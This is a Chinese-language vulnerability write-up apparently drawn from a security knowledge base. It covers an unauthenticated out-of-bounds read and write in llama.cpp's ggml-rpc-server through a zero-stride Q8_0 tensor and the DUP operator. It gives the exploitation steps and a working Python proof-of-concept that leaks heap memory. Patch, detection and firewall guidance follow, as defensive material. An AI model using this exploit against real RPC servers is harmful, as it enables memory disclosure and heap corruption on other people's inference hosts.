---
id: binary-pwn-ggml-rpc-zero-stride-tensor-nbytes-bypass-dup-oob-rw
title: llama.cpp ggml-rpc-server 未认证 GRAPH_COMPUTE 零步幅 Q8_0 张量：nb[0]=0 令 rpc_tensor_nbytes 算得 0 跳过 rpc_in_buffer，DUP 按 34 字节 type_size 越界读写进程堆（CVE-2026-155920）
type: scenario
domain: binary
path: binary/pwn
technique: ggml-rpc-zero-stride-tensor-nbytes-bypass-dup-oob-rw
tags:
- pwn
- llama-cpp
- ggml-rpc
- rpc
- unauthenticated
- tensor
- oob-read
- oob-write
- heap-buffer-overflow
- cve-2026-155920
- ai-inference
cve:
- CVE-2026-155920
severity: critical
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: 'llama.cpp b12658 至 b13467（CVE 描述所标提交区间；截至 2026-12-19 上游 PR #34105、#35110 均未合并）'
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:27:39+08:00'
  notes: '已对照原文与图 01/15/20/25 核对：CVE 号、b12658–b13467 受影响区间（图 01 CVE 页面原文）、CVSS 4.0 9.3 与 CWE-1284、机制、PoC 与实测输出一致；PR #34105/#35110 未合并状态与原文一致。'
url: /docs/binary/pwn/binary-pwn-ggml-rpc-zero-stride-tensor-nbytes-bypass-dup-oob-rw/
draft: false
kb_aliases:
- CVE-2026-155920
- GHSA-q78j-7p3f-mfmm
- ggml-rpc 零步幅张量越界读写
- llama.cpp ggml-rpc-server 未授权 RPC
- GRAPH_COMPUTE 张量描述符越界
- rpc_tensor nb[0]=0 绕过 rpc_in_buffer
- rpc_tensor_nbytes 校验绕过
- GGML_OP_DUP 越界拷贝
- BUFFER_GET_BASE 泄露进程基址
- GET_TENSOR 回读越界数据
- 零步幅量化张量越界
---

## 一句话结论

llama.cpp 的 RPC 远端执行端 `ggml-rpc-server` 在未认证的 `GRAPH_COMPUTE(10)` 路径里信任线缆张量描述符的步长 `nb[0]`：Q8_0（`blck_size=32`、`type_size=34`）把 `nb[0]` 置 0 后，`rpc_tensor_nbytes()` 按 `ne[0]*nb[0]/blck_size` 算出 `nbytes=0`，`deserialize_tensor()` 的 `if (buffer && nbytes > 0 && ...)` 门槛直接跳过 `rpc_in_buffer()` 边界检查，并把线缆 `nb`/`data` 原样写入 `ggml_tensor`；随后 `GGML_OP_DUP` 内核按 `ggml_type_size()`（34 字节）而不是 `nb[0]` 做 `memcpy`，于是源 `data` 可指向任意地址被读 34 字节、目标 `data` 可把 34 字节写到任意地址，把越界数据先 DUP 进缓冲区内正常张量再用 `GET_TENSOR(8)` 即可回读。一条 620 字节的 `GRAPH_COMPUTE` 请求就能在服务端进程中越界读写（CVE-2026-155920，CVSS 4.0 9.3，CWE-1284；受影响提交区间 b12658–b13467）。

## 原理

- **服务与攻击面**：`ggml-rpc-server` 是 llama.cpp RPC 模式的远端执行端，主节点的 `llama-server`/`llama-cli` 通过 `--rpc host:port` 注册远端设备，把一部分计算图交给它执行。默认 `-H 127.0.0.1 -p 50052`；改成 `-H 0.0.0.0` 时只打印 `WARNING: Host ('0.0.0.0') is != '127.0.0.1' ... Never expose the RPC server to an open network!`，不阻止启动。协议没有认证和加密：能路由到 50052 的主机（同网段、同容器网络 pod、内网被控机）都能直接发 `ALLOC_BUFFER(0)`、`GRAPH_COMPUTE(10)` 等命令。
- **帧格式与张量描述符**：请求为 `cmd(1B) | size(8B) | body`，有回复的命令再跟 `size(8B) | body`。用到的命令：`ALLOC_BUFFER(0)`、`BUFFER_GET_BASE(3)`（返回缓冲区在服务端进程内的真实基址）、`GET_TENSOR(8)`、`GRAPH_COMPUTE(10)`、`HELLO(14)`、`DEVICE_COUNT(15)`。`rpc_tensor` 是 `#pragma pack(1)` 的 296 字节，字段顺序：`id(Q) type(I) buffer(Q) ne[4](4I) nb[4](4I) op(I) op_params[16](16i) flags(i) src[10](10Q) view_src(Q) view_offs(Q) data(Q) name[64](64s) use_count(i)`。`GRAPH_COMPUTE` body = `device(I) uid(Q) n_nodes(I) [node_id(Q)]×n n_tensors(I) [rpc_tensor(296B)]×n`，1 个节点 2 个张量正好 620 字节。合法的图还有几条约束：张量 id 非 0 且不重复、源/节点引用的张量必须排在前面（拓扑序）、自定义算子（`op_params` 被当函数指针）会被 `rpc_check_node()` 拒绝、所有非空张量必须挂 `ALLOC_BUFFER` 发回的 buffer 句柄（`deserialize_tensors()` 拒绝“有 data 但没有合法 buffer”的张量）。
- **缺口一：校验用的 `nbytes` 来自线缆 `nb`，且 `nbytes==0` 时跳过边界检查**。`rpc_tensor_nbytes()`（ggml-rpc.cpp L1517）对 `blck_size > 1` 的类型算 `nbytes = ne[0]*nb[0]/blck_size`，再累加其余维 `(ne[i]-1)*nb[i]`（i=1..3）；任意 `ne[i]==0` 直接返回 `nbytes=0`。`deserialize_tensor()`（L1981）里实际检查是 `if (buffer && nbytes > 0 && !rpc_in_buffer(buffer, tensor->data, nbytes)) return nullptr;`——只在 `nbytes > 0` 时才调用 `rpc_in_buffer()`。Q8_0 `ne=[32,1,1,1]`、`nb=[0,0,0,0]` 代入得 `32*0/32 = 0`，检查被短路；随后 `result->nb[i] = tensor->nb[i]` 用线缆步长覆盖 `ggml_new_tensor_4d()` 算好的合法步长，`result->data = tensor->data` 原样接入，所以 `data = base - 0x40` 也能放行。
- **缺口二：DUP 内核按 `type_size` 拷贝，不读 `nb[0]`**。`ggml_compute_forward_dup()` 见源和目标同类型（Q8_0）就转 `ggml_compute_forward_dup_bytes()`；`ggml_is_contiguous_m_n()` 在 `ne[0] == blck_size`（32 == 32）时不检查 `nb[0]`、其余维 `ne[i] == 1` 时不检查 `nb[i]`，所以 `nb=[0,0,0,0]` 被判为连续；`ggml_compute_forward_dup_same_cont()`（ops.cpp L17）取 `nb0 = ggml_type_size(src0->type)`（Q8_0 = 34）、`nk = nelements/blck_size = 1`，执行 `memcpy((char *)dst->data + k0*nb0, (char *)src0->data + k0*nb0, (k1-k0)*nb0)`——拷 34 字节。校验端按 wire `nb` 算（0/1/33），内核按 `type_size` 的稠密足迹访问 34 字节，两边不一致即越界。
- **读**：源 Q8_0 `data=base-0x40`、`nb=[0,0,0,0]` → ASAN `heap-buffer-overflow ... READ of size 34`，地址 `0x...01c0 is located 64 bytes before 16384-byte region [base, base+0x4000)`；栈顶 `ggml_compute_forward_dup ops.cpp:533` ← `rpc_server::graph_compute ggml-rpc.cpp:2372`。
- **写**：把目标张量设成 `nb[0]=0`、`data=base+0x4000+0x40`、`op=DUP`、`src` 指向正常 Q8_0 源（`nb=[34,34,34,34]`、`data=base`）→ `memcpy` 写 34 字节到缓冲区外 → ASAN `WRITE of size 34 ... 64 bytes after 16384-byte region`。
- **回读**：直接对 `nb[0]=0`（`ggml_nbytes=0`）的张量发 `GET_TENSOR` 会被 `rpc_check_region()` 拒（`span > nbytes - offset`）。做法是让 DUP 先把任意地址的 34 字节拷进缓冲区内的正常目标张量（`nb=[34,34,34,34]`、`data=base+0x400`），再对该目标张量发 `GET_TENSOR(offset=0, size=34)`：`ggml_nbytes=32*34/32=34`，区间合法，返回 34 字节原始内存（Debug 构建读回 `0x55bbbfc6bed0`、`0x55bbbfc6c0f0` 两个缓冲区外堆指针）。整条链线上只有 620 字节的 `GRAPH_COMPUTE` 加一次 `GET_TENSOR`。
- **基址无需猜**：`ALLOC_BUFFER` 返回 `handle` 与 `actual_size`（如 `0x4000`），`BUFFER_GET_BASE(3)` 直接回该缓冲区在服务端进程里的真实基址，不用绕 ASLR；缓冲区大小也可自选。
- **修复与现状**：PR #34105（2026-12-08）加 `!empty && ggml_blck_size(type) > 1 && tensor->nb[0] < ggml_type_size(type)` 拒绝，并把检查改成 `if (buffer && (nbytes > 0 || tensor->data != 0) && !rpc_in_buffer(...))`；PR #35110（2026-12-18）去掉 `blck_size > 1` 限制，任意非空张量 `nb[0] < ggml_type_size(type)` 即拒，并收紧 `rpc_check_view()` 与空张量 data 判定，附带 tests/test-rpc-multi-server.cpp 线级回归测试。截至 2026-12-19 两个 PR 均 `state=open, merged=false`，上游 master 的 `ggml-rpc.cpp` 与 b13467 的 sha256 相同（ed7194d4…），尚未合并任何一版修复。
- **影响与边界**：未认证远程可越界读 34 字节、越界写 34 字节；读可回读内存（泄露指针/数据），写可破坏堆与进程内存。原文实测停在越界读写与进程崩溃（Debug 构建的 1024 字节写场景 SIGABRT），未给出 RCE 实证；CVE 页面把技术影响标为远程代码执行（CVSS 4.0 9.3）。

## 触发条件

- 目标运行受影响提交区间（b12658–b13467）的 `ggml-rpc-server`，监听端口（默认 50052）对攻击者可达（`-H 0.0.0.0`、容器网络或内网暴露；默认 `-H 127.0.0.1` 仍可被本机进程/本地用户连上）。
- 协议无鉴权：TCP 连通即可发任意 RPC 帧；攻击者先完成一次 `ALLOC_BUFFER`，拿到返回的 buffer 句柄（非空张量必须挂它）。
- 构造 `GRAPH_COMPUTE`：节点 id 引用目标张量，张量 id 非 0 且不重复，`src` 只引用排在前面的 id；用标准 `DUP(1)` 算子（`GGML_TENSOR_FLAG_COMPUTE=16`），不用会被 `rpc_check_node` 拒绝的自定义算子。
- 源/目标张量为 Q8_0（`type=8`，`ne[0]` 为 `blck_size=32` 的倍数，如 `[32,1,1,1]`），`nb[0]=0`（或 1/33 等小于 `type_size=34` 的值）让 `rpc_tensor_nbytes()` 返回 0 或小于 34。
- 读回读：DUP 目标是缓冲区内正常张量（`nb=[34,34,34,34]`、`data=base+0x400`），随后 `GET_TENSOR` 读它；写：目标 `nb[0]=0` 且 `data` 指向想写的位置。

## 利用步骤

1. 连 `rpc-server:50052`，发 `HELLO(14)`（24 字节 0）确认版本（响应版本 `12.0.0`）。
2. `ALLOC_BUFFER(0)`：body `struct.pack('<IQ', 0, 0x4000)` → 响应前 16 字节为 `handle, actual_size`；再 `BUFFER_GET_BASE(3)` body `struct.pack('<Q', handle)` → 8 字节 `base`。
3. 构造 `GRAPH_COMPUTE(10)` body（620 字节，device=0、uid=0、n_nodes=1、node=2、n_tensors=2）：
   - tensor[0] 源（id=1）：Q8_0，`buffer=handle`，`ne=[32,1,1,1]`，`nb=[0,0,0,0]`，`op=0`，`data=base-0x40`，`name='src_q80_nb0_0'`；
   - tensor[1] 目标（id=2）：Q8_0，`ne=[32,1,1,1]`，`nb=[34,34,34,34]`，`op=1(DUP)`，`flags=16`，`src=[1]`，`data=base+0x400`，`name='dst_dup'`。
4. 发送后 `GRAPH_COMPUTE` 不回复：跟一条 `DEVICE_COUNT(15)` 探测进程是否存活（ASAN 构建连接重置/进程退出；Debug 构建返回 1）。
5. 回读：`GET_TENSOR(8)` body = 目标张量的 296 字节描述符 + `struct.pack('<QQ', 0, 34)` → 响应 34 字节原始内存（含缓冲区外的堆指针）。
6. 写：tensor[0] 换成正常 Q8_0（`nb=[34,34,34,34]`、`data=base`），tensor[1] 改 `nb=[0,0,0,0]`、`data=base+0x4000+0x40`、`op=DUP`、`src=[1]` → DUP 把 34 字节写到缓冲区外 0x40 处。

## PoC

最小 Python 客户端（按原文 `rpc_poc.py` 的线格式整理，仅示意，不执行）：

```python
import socket, struct

TENSOR_FMT = '<QIQ4I4II16ii10QQQQ64si'  # 296B packed rpc_tensor

def recv_exact(s, n):
    buf = b''
    while len(buf) < n:
        c = s.recv(n - len(buf))
        if not c: raise EOFError
        buf += c
    return buf

def call(s, cmd, body=b'', reply=True):
    s.sendall(struct.pack('<BQ', cmd, len(body)) + body)
    if not reply: return None
    n = struct.unpack('<Q', recv_exact(s, 8))[0]
    return recv_exact(s, n)

def pack_tensor(tid, ttype, buf, ne, nb, op=0, op_params=b'', flags=0,
                src=(), data=0, name=b''):
    src = list(src) + [0] * (10 - len(src))
    op_params = op_params + b'\x00' * (64 - len(op_params))
    return struct.pack(TENSOR_FMT, tid, ttype, buf, *ne, *nb, op,
                       *struct.unpack('<16i', op_params), flags,
                       *src, 0, 0, data, name[:63], 0)

s = socket.create_connection(('127.0.0.1', 50052))
call(s, 14, b'\x00' * 24)                                   # HELLO
handle, actual = struct.unpack('<QQ', call(s, 0, struct.pack('<IQ', 0, 0x4000))[:16])
base = struct.unpack('<Q', call(s, 3, struct.pack('<Q', handle))[:8])[0]

src = pack_tensor(1, 8, handle, (32,1,1,1), (0,0,0,0), data=base - 0x40, name=b'src_q80_nb0_0')
dst = pack_tensor(2, 8, handle, (32,1,1,1), (34,34,34,34), op=1, flags=16,
                  src=[1], data=base + 0x400, name=b'dst_dup')
body = struct.pack('<IQI', 0, 0, 1) + struct.pack('<Q', 2) + struct.pack('<I', 2) + src + dst
call(s, 10, body, reply=False)                              # GRAPH_COMPUTE: DUP 34B @base-0x40 -> base+0x400
leak = call(s, 8, dst + struct.pack('<QQ', 0, 34))          # GET_TENSOR 回读 34B

# 写变体：src=正常 Q8_0(nb=[34,34,34,34], data=base)，
#         dst nb=[0,0,0,0]、data=base+0x4000+0x40、op=1、src=[1]
```

## 变体与关联

- **`nb[0]` 不必是 0**：`nb[0]=1`、`data=base+size-1` 时 `rpc_tensor_nbytes()` 得 `32*1/32=1`，`rpc_in_buffer(buffer, base+0x3fff, 1)` 合法，`memcpy` 仍拷 34 字节（前 1 字节界内、后 33 字节越界）；`nb[0]=33` 得 33 仍拷 34。边界实测：b13467 上 `nb[0]=33` 触发 READ of size 34，`nb[0]=34/35` 正常；p35110 上 `nb[0]=33` 被拒（`has nb[0] = 33 smaller than type size (34)`），34/35 放行。补丁比较 `nb[0]` 与 `type_size`，并非特判 0。
- **同 CVE 的另一条路径**：F32（`blck_size=1`）`nb[0]=0` + `RMS_NORM` 可写 1024 字节堆溢出，见 [[binary-pwn-ggml-rpc-f32-zero-stride-rms-norm-dst-nb-unchecked-heap-overflow]]。
- **`nbytes==0` 的另外三个校验绕过点**（原文实测均只验证到 `DEVICE_COUNT -> 1`，未给出越界实证；PR #35110 一并收紧）：空张量 `ne[0]=0` 但 `data=base-0x40`；零字节 view 的 `view_offs=0x4001`；`view_src->data == nullptr` 的非空 view 把 `view_offs` 填成 `base`。根因是 `rpc_check_view()` 首行 `ggml_nbytes(tensor) == 0` 即返回 true、`rpc_check_node()` 对零元素张量不要求 buffer、`view_src->data == nullptr` 时 `addr=0` 只校验了 `view_offs` 在 buffer 内。
- **检测与守卫**（`scan_graph_body` / `rpc_guard.py` / 补丁版拒绝日志）见 [[defense-detection-ggml-rpc-graph-compute-tensor-nb0-entry-guard]]。

## 检测与防御

- **修复**：上游 PR #35110（`!empty && tensor->nb[0] < ggml_type_size(type)` 拒绝；`nbytes==0 && data != 0` 也要过 `rpc_in_buffer`；`rpc_check_view` 收紧）；只合 PR #34105 不够（它只查 `blck_size > 1`，F32 路径仍在）。合并前可先打 #35110 等价补丁。
- **入口检测**：在 `GRAPH_COMPUTE` body 里逐个解析 296 字节 `rpc_tensor`（`type@8`、`ne@20`、`nb@36`、`op@52`），非空张量按类型表取 `type_size`，`nb[0] < type_size` 即判恶意（`scan_graph_body()`）；前接 TCP 守卫代理，命中就断开客户端、其余帧透传（实现见检测卡）。原文守卫实测：`q80_zero_dup` 被 DROP 且后端存活，`valid_control` 照常返回 `DEVICE_COUNT -> 1`。
- **补丁版日志**：`[deserialize_tensor] nb[0] = 0 is smaller than the q8_0 type size (34)`（#34105 风格）或 `[deserialize_tensor] tensor '...' (op ..., type ...) has nb[0] = ... smaller than type size (N)`（#35110 风格）；未打补丁的 b13467 在成功利用时没有日志，能看的信号只有进程异常退出（`free(): invalid size`、SIGABRT/SIGSEGV）、50052 上来自非推理节点的连接，以及 `DEVICE_COUNT` 前的连接重置。
- **网络隔离**：默认 `127.0.0.1` 不暴露到非可信网络；必须多机推理时在防火墙上只放行推理节点：`iptables -A INPUT -p tcp --dport 50052 ! -s 10.0.0.5 -j DROP`。
- **检测信号**：`BUFFER_GET_BASE(3)` 后紧跟 `GRAPH_COMPUTE(10)` 的短连接；`GRAPH_COMPUTE` body 恰为 620 字节且张量 `nb[0] < type_size`；单连接只发一次图请求 + `GET_TENSOR`（原文最小化线上足迹）。
